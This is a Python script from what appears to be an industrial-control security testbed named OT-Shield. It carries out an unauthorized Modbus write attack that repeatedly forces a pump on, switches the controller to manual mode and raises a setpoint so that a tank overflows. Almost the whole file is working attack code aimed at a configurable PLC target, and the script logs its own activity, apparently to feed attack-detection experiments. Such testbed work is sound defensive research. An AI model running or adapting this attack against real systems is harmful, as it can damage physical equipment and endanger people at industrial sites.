"""Unauthorized Modbus write attack: force manual_mode=1, pump_on=1, high_sp=100 to overflow tank."""

from __future__ import annotations

import argparse
import socket
import time

from otshield.attacks.common import (
    get_source_ip,
    log_attack,
    modbus_write_single_pdu,
    send_raw_mbap,
)


def run_write_attack(target_ip: str, port: int, duration: float, attacker_ip: str | None = None) -> None:
    src_ip = attacker_ip or get_source_ip(target_ip)
    start_ts = time.time()
    deadline = time.monotonic() + duration
    tx_id = 100
    sock: socket.socket | None = None

    print(f"[WRITE] Forcing pump ON + manual_mode + high_sp=100 on {target_ip}:{port} for {duration:.1f}s")
    try:
        while time.monotonic() < deadline:
            t0 = time.monotonic()
            if sock is None:
                try:
                    sock = socket.create_connection((target_ip, port), timeout=1.0)
                    sock.settimeout(0.5)
                except OSError:
                    time.sleep(0.2)
                    continue

            try:
                # FC 5: Force coil 1 (manual_mode) = ON (0xFF00)
                send_raw_mbap(sock, tx_id, 1, modbus_write_single_pdu(0x05, 1, 0xFF00))
                tx_id += 1
                # FC 5: Force coil 0 (pump_on) = ON (0xFF00)
                send_raw_mbap(sock, tx_id, 1, modbus_write_single_pdu(0x05, 0, 0xFF00))
                tx_id += 1
                # FC 6: Write holding register 1 (high_sp) = 100
                send_raw_mbap(sock, tx_id, 1, modbus_write_single_pdu(0x06, 1, 100))
                tx_id += 1
            except OSError:
                try:
                    sock.close()
                except OSError:
                    pass
                sock = None

            elapsed = time.monotonic() - t0
            time.sleep(max(0.02, 0.2 - elapsed))
    finally:
        if sock is not None:
            try:
                sock.close()
            except OSError:
                pass
        end_ts = time.time()
        log_attack("unauthorized_write", src_ip, target_ip, start_ts, end_ts)
        print(f"[WRITE] Finished ({end_ts - start_ts:.1f}s)")


def main() -> None:
    parser = argparse.ArgumentParser(description="OT-Shield Modbus unauthorized write attack")
    parser.add_argument("--target", default="10.0.0.20")
    parser.add_argument("--port", type=int, default=502)
    parser.add_argument("--duration", type=float, default=35.0)
    parser.add_argument("--attacker-ip", default=None)
    args = parser.parse_args()
    run_write_attack(args.target, args.port, args.duration, args.attacker_ip)


if __name__ == "__main__":
    main()
